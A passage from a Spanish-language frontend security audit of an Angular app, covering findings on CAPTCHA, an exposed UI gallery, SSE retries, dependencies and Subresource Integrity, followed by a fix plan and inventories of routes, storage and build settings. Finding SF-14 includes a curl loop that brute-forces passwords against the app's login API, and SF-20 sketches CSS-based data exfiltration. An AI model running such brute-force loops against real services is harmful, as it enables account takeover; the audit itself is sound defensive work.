No hay `<meta http-equiv="Content-Security-Policy">` ni el backend (cruzado con S-25) la emite por header. Si en algún punto se introduce un XSS reflejado o stored, no hay segunda línea de defensa.

**Mitigación propuesta:**
```html
<!-- index.html — política inicial conservadora -->
<meta http-equiv="Content-Security-Policy"
      content="default-src 'self';
               script-src 'self';
               style-src 'self' 'unsafe-inline' https://fonts.googleapis.com;
               font-src 'self' https://fonts.gstatic.com;
               img-src 'self' data: blob: https://res.cloudinary.com;
               connect-src 'self' https://api.compapptition.com;
               frame-ancestors 'none';
               base-uri 'self';
               form-action 'self';">
```
Probar exhaustivamente: si Angular en dev necesita `'unsafe-eval'`, usar dos `<meta>` distintos (uno para dev, otro para prod) o emitir el header desde el backend en producción.

**Esfuerzo:** S — testear que Tailwind/Google Fonts/Cloudinary cargan correctamente.

---

### SF-14 🟡 Medio — Sin CAPTCHA / rate-limit cliente en `/auth/registro`, `/auth/recuperar-password`, `/auth/login`
**Categoría:** forms · anti-abuse
**Ubicación:** `src/app/features/auth/{login,register,forgot-password}/*.page.ts`
**Cruzado con:** `2026-05-02-seguridad.md` — S-11 (sin rate-limit backend)

**Descripción:**
El backend no rate-limita estos endpoints (S-11). El cliente tampoco hace CAPTCHA, honeypot, ni delay entre intentos. Spam masivo de cuentas / brute force / spray attacks son triviales.

**Vector de ataque:**
```bash
# Brute force credenciales con un script:
for pwd in $(cat top1000.txt); do
  curl -X POST https://api.compapptition.com/auth/login \
       -H "Content-Type: application/json" \
       -d "{\"usernameOrEmail\":\"victima\",\"password\":\"$pwd\"}"
done
```

**Mitigación cliente (defensa en profundidad):**
- Honeypot field invisible (CSS hidden) en register: si viene rellenado, descartar antes de submit.
- Delay incremental en login tras N intentos en la misma sesión.
- hCaptcha / reCAPTCHA en register y forgot-password (pesado, requiere keys).

El fix real es backend — anotado aquí para recordar la coordinación.

**Esfuerzo:** M (honeypot trivial; CAPTCHA significa subir dependencia y key).

---

### SF-15 🟡 Medio — Ruta `/_ui` accesible públicamente (gallery interna sin guard)
**Categoría:** routes
**Ubicación:** `src/app/app.routes.ts:13-16`

**Descripción:**
```ts
{
  path: '_ui',
  loadComponent: () => import('@features/_ui-gallery/ui-gallery.page').then((m) => m.UiGalleryPage),
}
```
Sin `canActivate`. Cualquiera con la URL `https://compapptition.com/_ui` ve la galería de componentes interna: lista todos los iconos, botones, formularios, layouts. **No es una vulnerabilidad por sí sola** (no expone datos de usuarios), pero sí da reconnaissance: el atacante deduce qué componentes existen, qué iconos hay, qué dropdowns hay, qué patrones de UX usa la app.

Adicionalmente, en producción el bundle de `_ui-gallery.page` se descarga vía lazy y aparece en el grafo de chunks → **otro vector más para el reconnaissance**.

**Mitigación propuesta:**
```ts
// app.routes.ts — opción A: solo en dev
import { environment } from '@env/environment';

export const routes: Routes = [
  // ...
  ...(environment.production ? [] : [{
    path: '_ui',
    loadComponent: () => import('@features/_ui-gallery/ui-gallery.page').then((m) => m.UiGalleryPage),
  }]),
  // ...
];

// Opción B: detrás de adminGuard.
// Opción C: eliminar del build de producción configurando un fileReplacements.
```

**Esfuerzo:** XS.

---

### SF-16 🔵 Bajo — `console.error` en `main.ts` puede filtrar info de bootstrap
**Categoría:** errors · leak
**Ubicación:** `src/main.ts:10`

**Descripción:**
```ts
bootstrapApplication(App, appConfig)
  .catch((err) => console.error(err));
```
Si el bootstrap falla (mal config, dependencia rota), el error completo va a consola en producción. No es crítico — si bootstrap falla nada funciona — pero conviene silenciarlo en prod o reportarlo a un servicio.

**Mitigación propuesta:**
```ts
bootstrapApplication(App, appConfig)
  .catch((err) => {
    if (!environment.production) console.error(err);
    // En prod: enviar a Sentry / mostrar pantalla genérica de error.
  });
```

---

### SF-17 🔵 Bajo — Sin cap a la cantidad de retries del SSE; reconnect infinito si el token caducó
**Categoría:** sse
**Ubicación:** `src/app/core/services/notification.service.ts:74-83`

**Descripción:**
```ts
private scheduleReconnect(): void {
  if (!this.auth.isAuthenticated()) return;
  if (this.reconnectTimer) return;
  const delay = Math.min(this.retryDelayMs, 30_000);
  this.reconnectTimer = setTimeout(() => {
    this.reconnectTimer = null;
    this.retryDelayMs *= 2;  // backoff exponencial: 1.5s, 3s, 6s, …, capeado a 30s
    this.connect();
  }, delay);
}
```
El backoff cap es 30s, pero **no hay cap al número de intentos**. Si el token caducó y el backend devuelve 401 en cada handshake SSE, el cliente sigue intentando para siempre cada 30 segundos. No es un DoS al backend (cap exponencial protege), pero tampoco se da por vencido — degrada UX y desperdicia recursos.

**Mitigación propuesta:**
```ts
private retryAttempts = 0;
private static readonly MAX_RETRIES = 10;

private scheduleReconnect(): void {
  if (!this.auth.isAuthenticated()) return;
  if (this.reconnectTimer) return;
  if (this.retryAttempts >= NotificationService.MAX_RETRIES) {
    // Probable: token caducado. Forzar logout o avisar al usuario.
    this.auth.logout();
    return;
  }
  // ...
  this.retryAttempts++;
}

private onOpen(): void {
  this.retryAttempts = 0;
  this.retryDelayMs = 1_500;
}
```

---

### SF-18 🔵 Bajo — `_ui-gallery` se incluye en el bundle de producción aunque no tenga guard de admin
**Categoría:** bundle hygiene
**Ubicación:** `src/app/features/_ui-gallery/`

**Descripción:**
Aunque la lazy load ayuda a no descargar el chunk hasta que se navegue a `/_ui`, el chunk **existe** en `dist/.../browser/` y aparece en el grafo. Cualquier scrap de la SPA que liste chunks lo ve. Para evitar shipping completo de la página de demo:

```jsonc
// angular.json — fileReplacements para eliminar la página en prod
"production": {
  "fileReplacements": [
    {
      "replace": "src/app/features/_ui-gallery/ui-gallery.page.ts",
      "with": "src/app/features/_ui-gallery/ui-gallery.page.prod-stub.ts"
    }
  ]
}
```
Más simple: dejar la ruta en `app.routes.ts` solo si `!environment.production` (ver SF-15).

---

### SF-19 🔵 Bajo — Dev-only deps con CVE moderada (Vite, Hono) en `@angular/build`
**Categoría:** deps
**Ubicación:** `package.json` devDependencies; verificado con `npm audit`

**Descripción:**
`npm audit` produce 0 vulns en `--omit=dev` (deps de runtime limpias) pero con dev incluido aparecen 3 moderadas:
- `vite` (vía `@angular/build`)
- `@hono/node-server` (path traversal en serveStatic)
- `hono` (cookie name validation)

Ninguna es shipped al cliente. **No afectan al runtime.** Solo afectan al desarrollador en `ng serve`. Si el equipo de dev está en una red hostil, podría haber vector teórico contra la dev server. Casi cero relevancia.

**Mitigación:**
```bash
npm audit fix   # actualiza @angular/build a la última patch
```
Sin urgencia.

---

### SF-20 🔵 Bajo — Sin `Subresource Integrity` en `<link>` de Google Fonts
**Categoría:** csp · supply chain
**Ubicación:** `src/index.html:13-15`

**Descripción:**
Google Fonts se carga sin `integrity=` ni `crossorigin=anonymous`. Si Google Fonts CDN es comprometido o sufre BGP hijacking, el atacante puede inyectar CSS arbitrario (e indirectamente, exfiltrar datos vía `url(...)` en CSS o data exfiltration por background-image en selectores tipo `input[value^="a"]`).

Probabilidad bajísima. Anotado como hardening.

**Mitigación:** SRI no es práctico con Google Fonts (CSS dinámico). Mejor self-host las fuentes:
```html
<!-- En vez de Google Fonts CDN, descargar los .woff2 a public/fonts/ y servirlos
     desde el propio dominio. Beneficio extra: mejor rendimiento, sin tracking, CSP más estricta. -->
```

---

## Plan de acción priorizado

### Antes de abrir a usuarios reales — BLOQUEANTES (D24)

Estos tres tienen que estar resueltos antes del lanzamiento. Suman ~2-3 horas de trabajo + rebuild.

1. **SF-1** — Añadir `"sourceMap": false` al target `production` de `angular.json` y rehacer el build. Verificar que no quedan `.map` en `dist/.../browser/`. **Crítico de hardening: hoy estás regalando el código fuente.**
2. **SF-3** — Validar `returnUrl` en `login.page.ts` para que solo acepte rutas internas (`/app/...`). 10 líneas. **Open redirect activo.**
3. **SF-2** + **SF-4** (mismo refactor) — Dejar de persistir el `Usuario` decodificado en `localStorage` (derivar del JWT) y dejar de persistir el `refresh_token` (confiar en cookie HttpOnly del backend). Necesita coordinación con backend para confirmar que `/auth/refresh` lee la cookie sin necesidad del body. ~40 líneas en `AuthService`.

### Importante — Antes del primer ciclo de feedback de usuarios (1-2 sprints)

4. **SF-5** — Resetear signals de feature services al logout (o forzar `window.location.assign`).
5. **SF-6** — Allow-list en `auth.interceptor` para no adjuntar `Authorization` a URLs externas.
6. **SF-7** — Cerrar SSE explícitamente desde `clearSession`, sin depender de UI.
7. **SF-8** — Silenciar `console.error('[HTTP]', …)` en producción; sanitizar URLs con `?token=`.
8. **SF-10** — `replaceUrl: true` en el navigate post-logout.
9. **SF-11** — Limpiar `?token=` de la URL tras leerlo en reset-password.
10. **SF-12** — Listener `storage` en `AuthService` para sync entre pestañas.
11. **SF-13** — Definir CSP inicial en `<meta>`; testear que Tailwind / Google Fonts / Cloudinary cargan.

### Defensa en profundidad — Iteraciones posteriores

12. **SF-9** — Añadir `<meta name="referrer" content="strict-origin-when-cross-origin">`.
13. **SF-14** — Honeypot en register; reCAPTCHA en forgot-password (depende de S-11 backend).
14. **SF-15** + **SF-18** — Excluir `_ui-gallery` del bundle de producción.
15. **SF-16** — `console.error` de bootstrap en dev only.
16. **SF-17** — Cap de retries en SSE.
17. **SF-19** — `npm audit fix` periódico.
18. **SF-20** — Self-host de fuentes (mejora también CSP y rendimiento).

---

## Apéndice A — Inventario de rutas y guards

| Ruta | Componente | Guard | Lazy | Observaciones |
|---|---|---|---|---|
| `/` | `LandingPage` | — | sí (loadComponent) | Pública. OK. |
| `/_ui` | `UiGalleryPage` | **ninguno** | sí | **SF-15**: galería interna pública en prod. |
| `/auth` | `AuthLayout` | `guestGuard` | sí | OK — redirige a `/app/dashboard` si autenticado. |
| `/auth/login` | `LoginPage` | `guestGuard` (heredado) | sí | **SF-3** (open redirect en submit). |
| `/auth/register` | `RegisterPage` | `guestGuard` | sí | Sin CAPTCHA (SF-14). |
| `/auth/forgot-password` | `ForgotPasswordPage` | `guestGuard` | sí | Sin CAPTCHA (SF-14). |
| `/auth/reset-password` | `ResetPasswordPage` | `guestGuard` | sí | Token en URL (SF-11). |
| `/app` | `MainLayout` | `authGuard` | sí | OK. Hijos heredan. |
| `/app/dashboard` | `DashboardPage` | (hereda authGuard) | sí | OK. |
| `/app/competitions/**` | `COMPETITION_ROUTES` | (hereda) | sí | OK. RBAC granular en backend. |
| `/app/teams/**` | `TEAM_ROUTES` | (hereda) | sí | OK. |
| `/app/players/**` | `PLAYER_ROUTES` | (hereda) | sí | OK. |
| `/app/invitations/**` | `INVITATION_ROUTES` | (hereda) | sí | OK. |
| `/app/matches` | `MATCHES_ROUTES` | (hereda) | sí | OK. |
| `/app/notifications/**` | `NOTIFICATIONS_ROUTES` | (hereda) | sí | OK. |
| `/app/messages/**` | `MESSAGES_ROUTES` | (hereda) | sí | OK. |
| `/app/profile/**` | `PROFILE_ROUTES` | (hereda) | sí | OK. |
| `/app/admin/**` | `ADMIN_ROUTES` | `authGuard` + `adminGuard` (doble) | sí | **OK, doble verificación.** Pero recordar: `adminGuard` consulta `currentUser().esAdminSistema` que viene de `localStorage` (manipulable). Backend re-valida — la barrera real está en el API. |
| `/dashboard`, `/competitions`, etc. | redirects legacy | — | — | OK. Solo redirects, no lazy load no autenticado. |
| `/**` | `NotFoundPage` | — | sí | OK. Pública (correcto). |

**Hallazgos:**
- SF-15: `/_ui` sin guard. Reconnaissance.
- El `adminGuard` se aplica dos veces para `/app/admin/**` (en `main.routes.ts:50` y en `admin.routes.ts:7`). No es bug, es paranoia, está bien.
- Ningún `canMatch` definido. Como las rutas admin solo se descargan al navegar (lazy + canActivate), un usuario no-admin nunca descargará el chunk admin. **OK.**

---

## Apéndice B — Inventario de interceptors

| # | Nombre | Orden | Qué hace | Allow-list | Hallazgos |
|---|---|---|---|---|---|
| 1 | `authInterceptor` | 1º (`provideHttpClient(withInterceptors([authInterceptor, errorInterceptor]))`) | Añade `Authorization: Bearer <token>` si hay access_token en localStorage. | **No** | **SF-6** — adjunta a TODAS las URLs. |
| 2 | `errorInterceptor` | 2º | Mapea HttpErrorResponse → ApiError, dispara logout en 401, loguea a consola. | — | **SF-8** — `console.error` con body completo en prod. |

No hay refresh interceptor (no se intenta refrescar JWT al fallar 401). El refresh se invoca manualmente tras crear competición / aceptar invitación. **Esto evita race conditions** (no hay 5 requests llamando a /refresh simultáneamente) **pero** la UX es: cualquier 401 → logout. Aceptable en MVP.

---

## Apéndice C — Storage inventory

| Key | Storage | Tipo | Sensibilidad | Limpieza al logout | Hallazgo |
|---|---|---|---|---|---|
| `access_token` | localStorage | string (JWT HS512) | Alta — abre todo el API durante 15 min | ✓ | OK por sí solo, pero ver SF-2. |
| `refresh_token` | localStorage | string (UUID) | Crítica — re-emite tokens 7 días | ✓ | **SF-4** — duplicado de cookie HttpOnly. |
| `user` | localStorage | JSON `Usuario` decodificado | Crítica — incluye `esAdminSistema` + `rolesCompeticion[]` | ✓ | **SF-2** — exfiltración total con XSS. |

No se usa `sessionStorage`, no se manejan cookies desde el cliente (`document.cookie` no aparece en código).

**Otros lugares con datos sensibles del usuario (en memoria, no persistidos):**
- `AuthService.currentUserSignal` — OK, se resetea.
- `NotificationService._items` — **no se resetea (SF-5).**
- `MensajeriaService._conversaciones` — **no se resetea (SF-5).**
- `InvitacionService._recibidas / _enviadas` — **no se resetea (SF-5).**

---

## Apéndice D — Build config relevante

`angular.json` target `build`, configuración `production` (líneas 60-74):
```jsonc
{
  "production": {
    "budgets": [
      { "type": "initial", "maximumWarning": "500kB", "maximumError": "1MB" },
      { "type": "anyComponentStyle", "maximumWarning": "4kB", "maximumError": "8kB" }
    ],
    "outputHashing": "all"
  }
}
```

**Hallazgos:**
- **SF-1** — Falta `"sourceMap": false`. Resultado: 173 archivos `.map` en el dist. **Confirmado** que `main.js` referencia `//# sourceMappingURL=main.js.map` y los `.map` contienen nombres reales (`TOKEN_KEY`, `parseRolesFromJwt`, ...).
- Falta explicitar `"optimization": true` y `"namedChunks": false` (defaults en Angular 21 los aplican, pero conviene ser explícito).

`environment.prod.ts`:
```ts
export const environment = {
  production: true,
  apiUrl: 'https://api.compapptition.com',
};
```
- **OK.** No contiene secrets, solo URL pública. No hay api keys, no hay Cloudinary credentials, no hay Sentry DSN.

`environment.ts` (dev):
```ts
{ production: false, apiUrl: 'http://localhost:8080' }
```
- OK.

`index.html`:
- Sin `<meta name="referrer">` (SF-9).
- Sin `<meta http-equiv="Content-Security-Policy">` (SF-13).
- Sin `<meta name="theme-color">` problemático (sí está pero es color, no riesgo).
- `<base href="/">` correcto.
- Google Fonts cargado por CDN sin SRI (SF-20).

`package.json`:
- Sin scripts de pre-deploy que validen la ausencia de console.log o source maps. Conviene añadirlo.

---

## Apéndice E — Dependencias auditadas

`npm audit --omit=dev`:
```
{ "vulnerabilities": {}, "metadata": { "vulnerabilities": { "total": 0 } } }
```
**0 vulns en deps de runtime.** Excelente.

`npm audit` (incluye dev):
- 3 vulns moderate (todas en dev only):
  - `@angular/build` (vía `vite`)
  - `@hono/node-server` < 1.19.13 (path traversal)
  - `hono` < 4.12.12 (cookie name validation)
- **No afectan al runtime.** Anotado en SF-19.

Top dependencias de runtime (de `package.json`):
| Paquete | Versión | Estado |
|---|---|---|
| @angular/* | ^21.2.x | Última. Sin CVEs. |
| @fullcalendar/angular | ^6.1.20 | Sin CVE conocido (las 5.x tenían XSS, las 6.x lo corrigieron). |
| @fullcalendar/core, daygrid, list, timegrid, interaction | ^6.1.20 | OK. |
| rxjs | ~7.8.0 | OK. |
| tslib | ^2.3.0 | OK. |

**Conclusión deps:** runtime limpio. Mantener `npm audit` cada release.

---

*Auditoría realizada solo por lectura de código. No se ejecutó explotación real, no se modificó ningún fichero del frontend.*
